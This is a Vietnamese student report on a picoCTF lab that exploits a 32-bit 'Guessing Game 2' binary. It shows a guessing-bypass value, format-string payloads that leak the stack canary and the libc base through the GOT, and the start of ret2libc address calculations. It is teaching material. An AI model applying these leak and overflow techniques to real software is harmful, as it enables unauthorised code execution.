# BÁO CÁO KHAI THÁC — Guessing Game 2

| HỌ VÀ TÊN | MSSV |
| --- | --- |
| TÔ PHƯƠNG ĐAT | 24110086 |
| TRƯƠNG KHẮC NHẬT PHI | 24110120 |

- **Mục tiêu:** `guessing-game-2-vuln` (ELF 32-bit, No PIE, ASLR bật, NX, Full RELRO, Stack Canary)
- **Nguồn:** picoCTF / CyLab Security Academy (CMU) — [learn.cylabacademy.org](https://learn.cylabacademy.org/library?page=1&search=Guessing+Game+2)
- **Bản web tương tác:** [Báo cáo Khai thác — Guessing Game 2](https://datoxic.github.io/software_labs/)
- **Kết quả cuối cùng:** Mở được shell `/bin/sh` với đúng quyền của tiến trình bị khai thác (`uid=1000(tophuongdat)` trên môi trường lab local) thông qua **Ret-2-libc**.

> [!NOTE]
> **Vì sao bài lab này đáng đọc?** Khác với các bài buffer overflow cơ bản (thường tắt hết cơ chế bảo vệ), chương trình này **bật gần như đầy đủ lớp phòng thủ hiện đại** (`NX`, `Stack Canary`, `Full RELRO`, `ASLR` — chỉ tắt `PIE`). Vì vậy, không có chiêu nào giải quyết được chỉ bằng một bước: bài báo cáo sẽ đi từng bước từ phân tích, do thám cho tới khi **phối hợp 3 lỗi khác loại** thành một chuỗi khai thác hoàn chỉnh — rất sát với tư duy làm việc thực tế.

<details>
<summary><strong>Mục lục điều hướng nhanh (Pha 0 → Pha 9)</strong></summary>

- [Tóm tắt nhanh](#tóm-tắt-nhanh-cho-người-không-có-thời-gian-đọc-chi-tiết)
- [Giải thích khái niệm](#giải-thích-khái-niệm)
- [Cách tiếp cận](#cách-tiếp-cận)
- [PHA 0 — Trinh sát (Reconnaissance)](#pha-0--trinh-sát-reconnaissance)
- [PHA 1 — Đọc mã nguồn, khoanh vùng mục tiêu](#pha-1--đọc-mã-nguồn-khoanh-vùng-mục-tiêu)
- [PHA 2 — Lỗ hổng #1: Bypass đoán số (`get_random`)](#pha-2--lỗ-hổng-1-bypass-đoán-số-get_random)
- [PHA 3 — Lỗ hổng #2 + #3: Format String + Buffer Overflow trong `win()`](#pha-3--lỗ-hổng-2--3-format-string--buffer-overflow-trong-win)
- [PHA 4 — Tổng hợp kịch bản tấn công](#pha-4--tổng-hợp-kịch-bản-tấn-công)
- [PHA 5 — Thực thi: Leak Stack Canary](#pha-5--thực-thi-leak-stack-canary)
- [PHA 6 — Thực thi: Leak libc base qua "Format-String GOT Leak"](#pha-6--thực-thi-leak-libc-base-qua-kỹ-thuật-format-string-got-leak)
- [PHA 7 — Tính địa chỉ `system()`, `exit()`, `"/bin/sh"`](#pha-7--tính-địa-chỉ-system-exit-binsh)
- [PHA 8 — Xác định offset tràn bộ đệm tới Return Address](#pha-8--xác-định-offset-tràn-bộ-đệm-tới-return-address)
- [PHA 9 — Ráp payload, thực thi và kiểm chứng cuối cùng](#pha-9--ráp-payload-thực-thi-và-kiểm-chứng-cuối-cùng)
- [Tổng kết chuỗi lỗi](#tổng-kết-chuỗi-lỗi)
- [Bài học bảo mật & cách vá](#bài-học-bảo-mật--cách-vá)

</details>

---

## Tóm tắt nhanh (cho người không có thời gian đọc chi tiết)

Chương trình là một trò chơi đoán số: đoán đúng thì được nhập "tên người thắng cuộc". Có 3 lỗi lập trình nằm sẵn trong code:

1. Lập trình viên gõ thiếu dấu ngoặc (`return rand;` thay vì `return rand();`), vô tình làm cho "số cần đoán" **không hề ngẫu nhiên** — luôn là `-2623`. Nhờ vậy ta luôn thắng được trò chơi.
2. Khi thắng, chương trình in tên người chơi ra màn hình bằng 1 câu lệnh thiếu an toàn (`printf(winner)` thay vì `printf("%s", winner)`). Lỗi này cho phép ta **đọc trộm** những thứ máy tính đang giấu trong bộ nhớ — gồm 1 "con dấu bảo mật" (stack canary) và địa chỉ thật của thư viện hệ thống (`libc`) đang nằm ở đâu trong RAM (bình thường, địa chỉ này được xáo trộn ngẫu nhiên mỗi lần chạy để chống tấn công — kỹ thuật gọi là ASLR).
3. Phần nhập tên cũng không giới hạn độ dài (`gets()`), cho phép ta nhập **tràn ra ngoài vùng nhớ dành cho tên**, ghi đè lên phần điều khiển chương trình chạy tiếp theo ở đâu.

> [!IMPORTANT]
> **Kết hợp cả 3:** thắng trò chơi → đọc trộm "con dấu bảo mật" + vị trí thư viện hệ thống → rồi nhập 1 chuỗi dài đặc biệt để **ép chương trình chạy lệnh mở shell** (`/bin/sh`) thay vì chạy tiếp bình thường. Kết quả: thực thi được shell dưới đúng quyền của tiến trình đang chạy (`uid=1000(tophuongdat)` khi chạy local; nếu binary được chạy dưới quyền `root` trên server thì shell cũng sẽ có quyền `root`).

Phần còn lại của báo cáo giải thích **từng bước vì sao làm được** như vậy, có bằng chứng (lệnh + output thật) đi kèm.

## Giải thích khái niệm

- **Stack & Return address:** Vùng nhớ tạm lưu biến cục bộ của mỗi hàm cùng **return address** sau khi hàm chạy xong. Đổi được địa chỉ này đồng nghĩa với việc điều khiển được chương trình nhảy tới chỗ mình muốn.
- **Buffer Overflow:** Chương trình cho phép nhập quá kích thước vùng nhớ dự kiến (ví dụ > 512 byte), khiến dữ liệu thừa ghi đè sang vùng lân cận, bao gồm cả return address.
- **Stack Canary:** Giá trị bí mật đặt ngay trước return address; trước khi hàm kết thúc, chương trình kiểm tra xem giá trị này có bị đổi không để chặn tràn bộ đệm. Nếu biết trước được giá trị Canary, kẻ tấn công có thể điền lại cho khớp để vượt qua bước kiểm tra.
- **NX (No-eXecute):** Đánh dấu Stack chỉ chứa dữ liệu, không cho thực thi như mã lệnh — chặn kiểu tấn công nhét shellcode trực tiếp vào Stack.
- **ASLR & No PIE:** ASLR xáo trộn ngẫu nhiên vị trí Stack, Heap và thư viện như `libc` mỗi lần chạy. Tuy nhiên bài này tắt PIE (**No PIE**), nên địa chỉ các segment thuộc chính file thực thi vẫn cố định.
- **GOT / PLT & RELRO:** Vì địa chỉ hàm thư viện ngoài (`printf`, `rand`,...) bị ASLR xáo trộn, chương trình dùng bảng **GOT** (nằm ở địa chỉ cố định do No PIE) để lưu địa chỉ thật của các hàm này khi chạy. **RELRO** khóa quyền ghi lên GOT (không sửa được), nhưng **không khóa quyền đọc** nên ta vẫn đọc lén được địa chỉ thật từ đây.
- **Format String:** Khi `printf(input)` dùng trực tiếp chuỗi người dùng nhập làm chuỗi định dạng, các ký tự như `%x`, `%s` sẽ bị hiểu nhầm là tham số định dạng, khiến `printf` đọc và in ra dữ liệu từ bộ nhớ.
- **ret2libc:** Thay vì tự viết mã độc (bị NX chặn), kẻ tấn công ghi đè return address để nhảy thẳng vào hàm hợp lệ có sẵn trong thư viện `libc` (như `system("/bin/sh")`).

## Cách tiếp cận

- Báo cáo này mô phỏng đúng quy trình giống một hacker ngoài đời — không lao thẳng vào source code, mà **trinh sát**, rồi mới **thu hẹp dần** phạm vi nghi vấn, **xác định lỗ hổng**, và cuối cùng **tổng hợp thành kịch bản tấn công**.
- Mỗi phần tuân theo cấu trúc: **Đặt vấn đề → Phân tích → Kết luận → Kiểm chứng**, để không bước nào được chấp nhận nếu chưa có bằng chứng thực nghiệm đi kèm.

---

## PHA 0 — TRINH SÁT (Reconnaissance)

### Đặt vấn đề

Trong thực tế, một kẻ tấn công không được cấp sẵn Makefile hay thông tin các cờ bảo vệ. Dù đề bài này có đính kèm Makefile, nguyên tắc nghiệp vụ là **không tin tuyệt đối** vào nó — mọi kết luận về cơ chế bảo vệ phải được xác minh trực tiếp trên binary.

Câu hỏi cần trả lời trước khi đọc một dòng code nào: *Binary này chạy trên kiến trúc gì, và nó được bảo vệ bằng những cơ chế nào (NX, RELRO, Canary, PIE/ASLR)?*

### Phân tích

#### 1. Xác định kiến trúc & thông tin tổng quan

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ file guessing-game-2-vuln
guessing-game-2-vuln: ELF 32-bit LSB executable, Intel i386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, BuildID[sha1]=e6f790c46aab97c346bc8edb1d04a303ba2eeba0, for GNU/Linux 3.2.0, not stripped
```

| Trường | Ý nghĩa |
| --- | --- |
| `ELF 32-bit` / `Intel i386` | Chạy trên Linux 32-bit, con trỏ 4 byte |
| `LSB` | Little-Endian |
| `executable` | Vùng `.text` cố định trong RAM |
| `dynamically linked` | Không nhúng sẵn libc, gọi thư viện ngoài lúc chạy |
| `interpreter /lib/ld-linux.so.2` | Trình nạp động chạy trước `main()` |
| `not stripped` | Còn giữ tên hàm gốc — thuận lợi để phân tích |

#### 2. NX + RELRO — qua Program Headers

<details>
<summary>Xem output đầy đủ của <code>readelf -l guessing-game-2-vuln</code></summary>

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -l guessing-game-2-vuln

Elf file type is EXEC (Executable file)
Entry point 0x80490d0
There are 11 program headers, starting at offset 52

Program Headers:
  Type           Offset   VirtAddr   PhysAddr   FileSiz MemSiz  Flg Align
  PHDR           0x000034 0x08048034 0x08048034 0x00160 0x00160 R   0x4
  INTERP         0x000194 0x08048194 0x08048194 0x00013 0x00013 R   0x1
      [Requesting program interpreter: /lib/ld-linux.so.2]
  LOAD           0x000000 0x08048000 0x08048000 0x0048c 0x0048c R   0x1000
  LOAD           0x001000 0x08049000 0x08049000 0x00478 0x00478 R E 0x1000
  LOAD           0x002000 0x0804a000 0x0804a000 0x00290 0x00290 R   0x1000
  LOAD           0x002ebc 0x0804bebc 0x0804bebc 0x0014c 0x00150 RW  0x1000
  DYNAMIC        0x002ec4 0x0804bec4 0x0804bec4 0x000f8 0x000f8 RW  0x4
  NOTE           0x0001a8 0x080481a8 0x080481a8 0x00044 0x00044 R   0x4
  GNU_EH_FRAME   0x0020d4 0x0804a0d4 0x0804a0d4 0x0005c 0x0005c R   0x4
  GNU_STACK      0x000000 0x00000000 0x00000000 0x00000 0x00000 RW  0x10
  GNU_RELRO      0x002ebc 0x0804bebc 0x0804bebc 0x00144 0x00144 R   0x1
```

</details>

- **`GNU_STACK` (`RW`, không có `E`) → Bật NX:** Stack chỉ được phép đọc/ghi dữ liệu, **không được chạy như mã lệnh**. Vì vậy không thể nhét shellcode vào Stack để chạy trực tiếp.
- **`GNU_RELRO` (`R`, đi kèm cờ `BIND_NOW`) → Full RELRO:** Ngay khi chương trình nạp xong địa chỉ các hàm thư viện, bảng GOT sẽ bị khóa thành **chỉ đọc**. Hệ quả là ta không sửa được GOT để đổi hướng hàm, nhưng vẫn **đọc** được để leak địa chỉ `libc`.
- **Các đoạn `LOAD` tách quyền rõ ràng:** Phần code chỉ cho đọc và chạy (`R E`), phần dữ liệu chỉ cho đọc và ghi (`RW`), phần hằng số chỉ cho đọc (`R`). Không có vùng nào vừa sửa được vừa chạy được, đúng với tinh thần của NX.

#### 3. Stack Canary

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -sW guessing-game-2-vuln | grep stack_chk_fail
     5: 00000000     0 FUNC    GLOBAL DEFAULT  UND __stack_chk_fail@GLIBC_2.4 (4)
    28: 00000000     0 FUNC    GLOBAL DEFAULT  UND __stack_chk_fail@GLIBC_2.4
    48: 08049450    20 FUNC    GLOBAL HIDDEN    13 __stack_chk_fail_local
```

Sự hiện diện của `__stack_chk_fail` (được `ld.so` điền địa chỉ thật lúc chạy) và hàm bọc nội bộ `__stack_chk_fail_local` khẳng định **Stack Canary đang bật**.

#### 4. PIE / ASLR

```bash
readelf -h guessing-game-2-vuln | grep Type   # -> Type: EXEC (không phải DYN) => No PIE
cat /proc/sys/kernel/randomize_va_space       # -> 2 => ASLR bật đầy đủ (stack/heap/libc)
```

### Kết luận

| Cơ chế | Trạng thái | Ý nghĩa |
| --- | --- | --- |
| Kiến trúc | `ELF 32-bit i386` | Con trỏ 4 byte, tham số qua stack |
| PIE / ASLR | `No PIE` + `ASLR = 2` | Binary chính cố định địa chỉ; Stack/Heap/`libc` ngẫu nhiên |
| NX | Bật | Không chạy được mã trên stack |
| RELRO | Full | GOT chỉ đọc (nhưng **đọc vẫn được**, chỉ cấm ghi) |
| Stack Canary | Bật | Phát hiện tràn bộ đệm trước khi hàm `return` |

→ Hướng tấn công khả thi nhất khi NX bật là **ret2libc** (mượn code có sẵn trong libc thay vì tiêm shellcode). Nhưng muốn ret2libc, phải vượt qua được **ASLR trên libc** và **Stack Canary** — đây là 2 mục tiêu chính cần giải quyết ở các pha sau.

---

## PHA 1 — ĐỌC MÃ NGUỒN, KHOANH VÙNG MỤC TIÊU

### Đặt vấn đề

Đã biết hàng rào phòng thủ, giờ cần biết **logic chương trình** để tìm nơi hàng rào có khe hở.

### Phân tích

<details open>
<summary>Mã nguồn trung tâm (<code>guessing-game-2-vuln.c</code>)</summary>

```c
#define BUFSIZE 512

long get_random() {
    return rand;
}

int do_stuff() {
    long ans = (get_random() % 4096) + 1;
    int res = 0;

    printf("What number would you like to guess?\n");
    char guess[BUFSIZE];
    fgets(guess, BUFSIZE, stdin);

    long g = atol(guess);
    if (!g) {
        printf("That's not a valid number!\n");
    } else {
        if (g == ans) {
            printf("Congrats! You win! Your prize is this print statement!\n\n");
            res = 1;
        } else {
            printf("Nope!\n\n");
        }
    }
    return res;
}

void win() {
    char winner[BUFSIZE];
    printf("New winner!\nName? ");
    gets(winner);
    printf("Congrats: ");
    printf(winner);
    printf("\n\n");
}

int main(int argc, char **argv) {
    ...
    while (1) {
        res = do_stuff();
        if (res) {
            win();
        }
    }
}
```

</details>

### Kết luận

- Ý đồ thiết kế: sinh 1 số ngẫu nhiên (1 – 4096), người chơi đoán qua `fgets()` + `atol()`, đoán đúng thì vào `win()`.
- Có 2 điểm khả nghi cần đào sâu:
  1. `get_random()` — cú pháp `return rand;` (thiếu `()`) trông như lỗi gõ nhầm của lập trình viên.
  2. `win()` — dùng `gets()` không giới hạn độ dài và `printf(winner)` không có `"%s"`.

---

## PHA 2 — LỖ HỔNG #1: BYPASS ĐOÁN SỐ (`get_random`)

### Đặt vấn đề

Nếu `rand` là một *hàm sinh số ngẫu nhiên thật*, việc đoán trúng `ans` một cách ổn định là bất khả thi do xác suất rất thấp (chỉ `1/4096` ở mỗi lần đoán, không đủ để lặp lại nhiều lượt trong cùng một tiến trình). Nhưng cú pháp `return rand;` rất đáng ngờ — cần xác minh nó **có thực sự ngẫu nhiên hay không và gây ra hậu quả gì**.

### Phân tích

#### Bước 1 — `get_random()` không gọi `rand()`, chỉ lấy địa chỉ của nó

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ objdump -d -M intel guessing-game-2-vuln | grep -A 7 "<get_random>:"
080491e6 <get_random>:
 80491e6:	55                   	push   ebp
 80491e7:	89 e5                	mov    ebp,esp
 80491e9:	e8 50 02 00 00       	call   804943e <__x86.get_pc_thunk.ax>
 80491ee:	05 ce 2d 00 00       	add    eax,0x2dce
 80491f3:	8b 80 3c 00 00 00    	mov    eax,DWORD PTR [eax+0x3c]
 80491f9:	5d                   	pop    ebp
 80491fa:	c3                   	ret
```

Không có lệnh `call rand` nào — chỉ có `mov eax, DWORD PTR [eax+0x3c]`, tức là **đọc giá trị tại một ô nhớ** là GOT entry của `rand` rồi trả về **giá trị đó** → không gọi hàm. Đây chính xác là hệ quả của thiếu dấu `()`.

#### Bước 2 — ASLR dịch chuyển libc theo bội số trang nhớ (`0x1000`)

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7cd3000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7d40000)
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ ldd guessing-game-2-vuln | grep libc
        libc.so.6 => /usr/lib32/libc.so.6 (0xf7d17000)
        ... (nhiều lần khác, luôn tận cùng bằng 000)
```

→ Mỗi lần chạy, base address của libc đổi, nhưng **luôn là bội số của `0x1000`** — đây là cơ chế ASLR trên Linux → dịch chuyển theo bội kích thước của trang nhớ (ở đây là 4096 byte).

#### Bước 3 — Offset của `rand` bên trong libc là hằng số

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -s guessing-game-2-libc.so.6 | grep " rand@@"
  1728: 000405c0     5 FUNC    GLOBAL DEFAULT   15 rand@@GLIBC_2.0
```

`0x000405c0` là **offset (khoảng cách cố định)** từ địa chỉ gốc `libc_base` tới hàm `rand`. Dù ASLR có đổi `libc_base` mỗi lần chạy, khoảng cách này vẫn không đổi (vì cùng file `libc.so.6`), nên luôn có: `libc_base = rand - 0x000405c0`.

#### Bước 4 — Ghép lại: vì sao `ans` luôn ra `-2623`

- Địa chỉ ngay lúc chạy chương trình của `rand` = `libc_base + 0x405c0`. Vì `libc_base` tận cùng `000`, địa chỉ này luôn có dạng `0xf7...5c0`.
- `get_random()` trả về giá trị này dưới kiểu `long` có dấu. Vì bit cao nhất = `1` (bắt đầu bằng `f`), nó được hiểu là **số âm**.
- `(get_random() % 4096)`: phép chia dư chỉ giữ lại 12 bit thấp — đúng phần **bất biến** (`0x5c0` = 1472), bất kể `libc_base` là gì.
- Với số âm, `%` trong C trả phần dư âm: `1472 − 4096 = −2624`.
- Cộng `1` theo công thức `(get_random() % 4096) + 1` → `ans = −2623`.

### Kết luận

`ans` trong `do_stuff()` **không hề ngẫu nhiên** — nó luôn cố định bằng `-2623` với cùng 1 bản `libc.so.6`, bất kể ASLR chạy lại bao nhiêu lần. Đây là điều kiện **cần** để vào được `win()`.

### Kiểm chứng

Chạy thử với **bộ thư viện đi kèm đề bài** (`guessing-game-2-ld-linux.so.2` + `libc.so.6` trỏ tới `guessing-game-2-libc.so.6`):

![Chạy với libc đi kèm đề bài: -2623 thắng](./report.assets/image.png)

Ngược lại, nếu chạy trực tiếp `./guessing-game-2-vuln` (dùng `libc` mặc định của hệ thống):

![Chạy với libc hệ thống: -2623 báo Nope](./report.assets/image-2.png)

---

## PHA 3 — LỖ HỔNG #2 + #3: FORMAT STRING + BUFFER OVERFLOW TRONG `win()`

### Đặt vấn đề

Khi vào được `win()` lúc này mới có giá trị. Ta phát hiện được hai dòng đáng ngờ:

```c
void win() {
    char winner[BUFSIZE];      // 512 byte
    printf("New winner!\nName? ");
    gets(winner);               // (1) khong gioi han do dai
    printf("Congrats: ");
    printf(winner);              // (2) khong co "%s"
    printf("\n\n");
}
```

Nhưng ở phía trên ta đã biết được rằng **NX** chặn chạy shellcode trên stack, và **Canary** chặn tràn bộ đệm đơn thuần. **→ Vậy làm sao khai thác được 2 lỗi này mà không bị chặn?**

### Phân tích

- `gets(winner)` → **Buffer Overflow kinh điển**, không giới hạn độ dài input, có thể ghi đè tới tận return address.
- `printf(winner)` → **Format String Vulnerability**: `winner` là dữ liệu người dùng, được truyền thẳng làm *format string* thay vì tham số (`printf("%s", winner)`). Kẻ tấn công có thể nhúng `%x`, `%s`, `%n`... vào input để điều khiển `printf` đọc/ghi bộ nhớ tùy ý.
- Mấu chốt gỡ bí: `main()` bọc mọi thứ trong `while(1)`:

```c
while (1) {
    res = do_stuff();
    if (res) {
        win();
    }
}
```

→ Vì cứ ở trong vòng lặp `while(1)` vô tận nên những thông tin mà ta có được sẽ vẫn còn giá trị hiệu lực và không sợ bị các kiến trúc bảo vệ làm các giá trị đó bị phế, mất tác dụng.

### Kết luận

Kết hợp `while(1)` + `printf(winner)` + `gets(winner)` cho phép:

1. Dùng `printf(winner)` (lần 1) để **leak thông tin cần thiết** (canary, địa chỉ libc) mà không làm crash chương trình.
2. Dùng `gets(winner)` (lần 2) để **tràn bộ đệm có kiểm soát**, ghi đè return address bằng địa chỉ đã tính được ở bước 1.

![Sơ đồ 3 lần gọi win() trong cùng 1 tiến trình](./report.assets/image-9.png)

*Nói dễ hiểu: vì cả 3 lượt đều nằm trong cùng một lần chạy chương trình (nhờ vòng lặp `while(1)`), nên giá trị Canary và `libc_base` đọc được ở lượt đầu vẫn dùng lại ngon lành ở lượt cuối.*

---

## PHA 4 — TỔNG HỢP KỊCH BẢN TẤN CÔNG

- **Giai đoạn A** (`get_random()` bug) — điều kiện **cần** để chạm được `win()`: gửi `-2623`.
- **Giai đoạn B** (`printf(winner)`, lần 1 trong `win()`) — **do thám**: leak Stack Canary + leak địa chỉ libc.
- **Giai đoạn C** (`gets(winner)`, lần 2 trong `win()`) — **tấn công**: tràn bộ đệm, ghi đè return address thành `system()`, dựng sẵn `exit()` + `"/bin/sh"` theo đúng convention gọi hàm trên x86.

---

## PHA 5 — THỰC THI: LEAK STACK CANARY

### Đặt vấn đề

Muốn thành công buffer-overflow chèn lên tới được return address mà không bị `__stack_chk_fail` chặn đứng, phải biết **chính xác giá trị canary** để điền đúng vào payload.

### Phân tích

#### Xác nhận vị trí canary bằng GDB

```bash
gdb ./guessing-game-2-vuln
(gdb) disas win
```

<details open>
<summary>Disassembly phần kiểm tra Stack Canary trong <code>win()</code></summary>

```asm
0x0804931e <+0>:     push   ebp
0x0804931f <+1>:     mov    ebp,esp
0x08049321 <+3>:     push   ebx
0x08049322 <+4>:     sub    esp,0x214
0x08049328 <+10>:    call   0x8049120 <__x86.get_pc_thunk.bx>
0x0804932d <+15>:    add    ebx,0x2c8f
0x08049333 <+21>:    mov    eax,gs:0x14
0x08049339 <+27>:    mov    DWORD PTR [ebp-0xc],eax
...
0x08049353 <+53>:    lea    eax,[ebp-0x20c]     ; dia chi dau buffer 'winner'
0x08049359 <+59>:    push   eax
0x0804935a <+60>:    call   0x8049050 <gets@plt>
...
0x08049399 <+123>:   mov    eax,DWORD PTR [ebp-0xc]
0x0804939c <+126>:   sub    eax,DWORD PTR gs:0x14
0x080493a3 <+133>:   je     0x80493aa <win+140>
0x080493a5 <+135>:   call   0x8049450 <__stack_chk_fail_local>
0x080493aa <+140>:   mov    ebx,DWORD PTR [ebp-0x4]
0x080493ad <+143>:   leave
0x080493ae <+144>:   ret
```

</details>

- **Đầu hàm**: `gs:0x14` (giá trị bí mật hệ thống) được copy vào `[ebp-0xc]` — đây chính là canary được "cắm cọc".
- **Cuối hàm**: đọc lại `[ebp-0xc]`, trừ cho `gs:0x14`. Nếu `== 0` → `ret` bình thường; nếu khác → gọi `__stack_chk_fail_local` (crash có kiểm soát).
- Buffer `winner` nằm tại `[ebp-0x20c]`. Khoảng cách từ đầu buffer tới canary: `0x20c − 0xc = 0x200 = 512` byte — **đúng bằng** `BUFSIZE`, tức canary nằm ngay sau byte cuối cùng của buffer.

#### Xác định offset `%N$x` để đi tới đúng chỗ trong stack đang lưu canary — bằng format string `printf(winner)`

Lúc `printf(winner)` được gọi, ta chưa biết khoảng cách trên stack từ `esp` tới đầu bộ đệm `winner` là bao nhiêu. Cách đơn giản nhất là đặt một chuỗi đánh dấu dễ thấy như `AAAA` = `0x41414141` ở đầu input rồi dùng `%x`/`%p` quét stack để tìm đúng vị trí thứ tự của nó:

![Quét stack bằng marker AAAA.%x...](./report.assets/image-3.png)

Đếm từ trái sang phải trong kết quả in ra, ta thấy `AAAA` (`0x41414141`) nằm đúng ở **vị trí thứ 7** — tức là `%7$x` hay `%7$s` sẽ đọc đúng vào **4 byte đầu tiên của bộ đệm `winner`** (ta sẽ dùng lại vị trí này ở Pha 6 để leak GOT).

*(Trong ảnh trên hiện `414141c3` là do đầu input dính 1 byte lạ; nếu gõ sạch `AAAA` thì sẽ ra đúng `41414141` ở ô thứ 7.)*

Vì `winner` dài 512 byte (tương đương **128 ô** 4 byte), ta nhẩm nhanh vị trí của Canary nằm ngay sau `winner` là `7 + 128 = 135` → tương ứng với `%135$x`.

> [!WARNING]
> Số `N` trong `%N$x` chỉ đơn giản là **số thứ tự ô mà `printf` đếm được** tính từ lúc nó bắt đầu đọc stack, **không phải** khoảng cách từ `EBP` của hàm `win()`. Vì vậy, cách nhanh và chắc chắn nhất để tìm đúng vị trí luôn là gửi chuỗi đánh dấu (`AAAA`) rồi đếm trực tiếp như trên.

### Kết luận

Canary được leak bằng payload `%135$x` → Tức là nhảy lên 135 ô để đọc giá trị tại đó.

### Kiểm chứng

![Leak Canary thành công bằng %135$x](./report.assets/image-4.png)

---

## PHA 6 — THỰC THI: LEAK LIBC BASE QUA KỸ THUẬT "FORMAT-STRING GOT LEAK"

### Đặt vấn đề

Vượt qua được Canary vẫn còn một rào cản nữa là **ASLR trên `libc`**: muốn gọi `system("/bin/sh")` thì phải biết `libc_base` (địa chỉ gốc của `libc`), nhưng con số này bị xáo trộn mỗi lần chạy.

**Ý tưởng:** Vì chương trình tắt PIE (**No PIE**), vị trí các vùng trong file ELF không đổi giữa các lần chạy — đồng nghĩa **địa chỉ từng ô trong bảng GOT luôn cố định** (luôn biết chính xác ô nào tương ứng với hàm nào). Thứ duy nhất thay đổi do ASLR là **giá trị nằm bên trong ô đó**, chính là địa chỉ thật của hàm `libc` khi chương trình đang chạy.

Vì vậy, ta chỉ cần đặt địa chỉ cố định của một ô GOT vào input, rồi lợi dụng lỗi `printf()` (với `%7$s`) để **đọc giá trị đang nằm tại địa chỉ đó** → từ địa chỉ thật của hàm, trừ đi offset cố định là ra `libc_base`.

### Phân tích

#### Bước 1 — Tìm địa chỉ ô GOT của `rand`

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -r guessing-game-2-vuln | grep "rand"
0804bff8  00000c06 R_386_GLOB_DAT    00000000   rand@GLIBC_2.0
```

→ `0x0804bff8` là địa chỉ ô GOT của `rand` — **cố định** vì No PIE.

**Trong bảng GOT thường có 2 kiểu điền địa chỉ:**

| Loại | Dùng cho | Khi nào được điền địa chỉ thật? |
| --- | --- | --- |
| `R_386_JUMP_SLOT` (`printf`, `gets`...) | Hàm được gọi bình thường | Thường chỉ điền khi hàm được **gọi lần đầu** *(riêng bài này có bật `BIND_NOW` nên được điền luôn từ đầu)* |
| `R_386_GLOB_DAT` (`rand`, `stdin`, `stdout`) | Biến hoặc hàm bị lấy địa chỉ trực tiếp | Luôn được điền **ngay lúc chương trình khởi động**, trước cả `main()` |

→ Vì `rand` là loại `R_386_GLOB_DAT`, ô GOT của nó **chắc chắn đã chứa sẵn địa chỉ thật** từ đầu — đọc lúc nào cũng có giá trị chuẩn, không lo gặp ô rỗng.

#### Bước 2 — Chèn địa chỉ GOT vào buffer, dùng `%7$s` để đọc giá trị tại địa chỉ

- Ở Pha 5 ta đã biết **ô thứ 7** tương ứng đúng với **4 byte đầu của bộ đệm `winner`**. Giờ ta đặt địa chỉ ô GOT của `rand` (`0x0804bff8`) vào đúng 4 byte đầu đó rồi nối thêm `%7$s`.
- Vì địa chỉ `0x0804bff8` chứa các byte không thể gõ tay trên bàn phím, từ bước này ta dùng **Python + thư viện `pwntools`** để gửi/nhận dữ liệu tự động:
  - `p32(x)`: chuyển một số 32-bit thành 4 byte theo thứ tự little-endian.
  - `u32(b)`: chuyển ngược 4 byte little-endian thành số 32-bit.

```python
GOT_RAND = 0x0804bff8
payload = p32(GOT_RAND) + b"%7$s"
# Chuỗi byte thật: b"\xf8\xbf\x04\x08%7$s"
```

**Output trả về có cấu trúc:**

```text
[4 byte đầu]  = chính GOT_RAND bị in lại y nguyên (vì nó là dữ liệu thô, không phải format specifier)
[4 byte tiếp] = giá trị THẬT nằm tại địa chỉ GOT_RAND = địa chỉ runtime của rand() trong libc
```

- Nếu dùng `%7$x`, `printf` chỉ in lại chính con số `0x0804bff8` (địa chỉ ta vừa nhập vào).
- Dùng `%7$s`, `printf` sẽ coi `0x0804bff8` là một con trỏ và **in ra dữ liệu đang nằm tại địa chỉ đó** — chính là địa chỉ thật của `rand()` trong `libc`.

#### Bước 3 — Suy ra `libc_base`

```python
rand_runtime = u32(output[4:8])
libc_base = rand_runtime - 0x405c0   # 0x405c0 = offset cua rand trong libc (Pha 2)
```

Vì `rand_runtime = libc_base + offset_cố_định`, nên `libc_base` phải là **bội số của `0x1000`** nếu phép tính đúng (hệ quả trực tiếp từ cơ chế ASLR đã phân tích ở Pha 2).

### Kết luận

Thay vì mò ngẫu nhiên trên stack, ta chỉ cần đặt địa chỉ ô GOT cố định của `rand` (`0x0804bff8`) vào đầu input, dùng `%7$s` để đọc ra địa chỉ thật của `rand()` trong `libc`, rồi trừ đi offset `0x405c0` là tính được chính xác `libc_base`.

**Full RELRO không chặn được cách này** vì nó chỉ khóa quyền **ghi**, còn ta chỉ cần **đọc** bảng GOT.

### Kiểm chứng

Gửi payload trên qua `pwntools`, tách 4 byte sau header để tính `libc_base`, rồi so sánh trực tiếp với dòng đầu tiên của `libc.so.6` trong `/proc/<pid>/maps`:

Trên Linux, file ảo `/proc/<pid>/maps` (với `<pid>` là mã số của tiến trình đang chạy) liệt kê bản đồ địa chỉ thật của mọi vùng nhớ và thư viện đã nạp vào RAM. Ta đọc dòng đầu tiên của `libc.so.6` trong file này để lấy **địa chỉ gốc thật** làm đáp án đối chiếu với con số `libc_base` vừa tính được.

```text
rand_runtime       = 0xf7ced5c0
computed libc_base = 0xf7cad000
real libc_base     = 0xf7cad000  (from /proc/14961/maps)
aligned 0x1000?    = True
MATCH?             = True
```

Hai con số khớp nhau hoàn toàn và chia hết cho `0x1000`, xác nhận kỹ thuật leak `libc_base` qua GOT của `rand` hoạt động đúng.

---

## PHA 7 — TÍNH ĐỊA CHỈ `system()`, `exit()`, `"/bin/sh"`

### Đặt vấn đề

Có `libc_base`, cần biết offset tĩnh của 3 mục tiêu để tính địa chỉ runtime thật.

### Phân tích

```bash
tophuongdat@DESKTOP-AJJM6D1:~/software_labs$ readelf -s libc.so.6 | grep -E " (system|exit)@@"
   579: 0003e5b0    35 FUNC    GLOBAL DEFAULT   15 exit@@GLIBC_2.0
  1147: 0004f8e0    55 FUNC    WEAK   DEFAULT   15 system@@GLIBC_2.0
```

